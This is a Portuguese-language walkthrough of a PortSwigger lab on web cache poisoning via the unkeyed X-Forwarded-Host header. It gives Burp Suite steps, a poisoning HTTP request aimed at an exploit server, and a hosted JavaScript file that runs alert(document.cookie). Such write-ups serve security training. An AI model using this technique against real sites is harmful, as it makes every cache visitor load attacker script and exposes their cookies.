# Lab 01 — Web Cache Poisoning with an Unkeyed Header

**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-header  
**Categoria:** Web Cache Poisoning

## Objetivo
Envenenar o cache com uma resposta que execute `alert(document.cookie)` no navegador do visitante.

## Vulnerabilidade
O servidor usa o header `X-Forwarded-Host` (não incluído na cache key) para gerar URLs absolutas em importações de JavaScript. Como esse header é ignorado pelo cache mas processado pelo servidor, qualquer usuário que receba a resposta envenenada executa o script do atacante.

## Passos para resolver
1. Abra o Burp Suite e navegue até a página inicial do lab capturando a requisição no Proxy
2. Envie a requisição `GET /` para o Repeater
3. Adicione um parâmetro cache-buster: `GET /?cb=1234`
4. Adicione o header `X-Forwarded-Host: example.com` e envie a requisição
5. Observe na resposta que o header é usado para gerar URL absoluta de `/resources/js/tracking.js`
6. No servidor de exploração, crie o arquivo `/resources/js/tracking.js` com o conteúdo `alert(document.cookie)`
7. Altere o header para: `X-Forwarded-Host: SEU-ID.exploit-server.net`
8. Reenvie a requisição várias vezes até observar a URL do exploit server refletida na resposta e `X-Cache: hit` no header de resposta
9. Remova o parâmetro `?cb=1234` da URL
10. Continue reenviando até envenenas o cache da rota `/`

## Payload
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net

```

Conteúdo do arquivo no exploit server (`/resources/js/tracking.js`):
```javascript
alert(document.cookie)
```

## Por que funciona
O header `X-Forwarded-Host` não faz parte da cache key — o cache ignora seu valor ao decidir se uma resposta está armazenada. No entanto, o servidor backend o processa e gera a URL do script de rastreamento dinamicamente. Ao envenenar o cache sem o cache-buster, todos os usuários que acessarem `/` receberão a resposta cacheada que importa o JavaScript malicioso do exploit server.
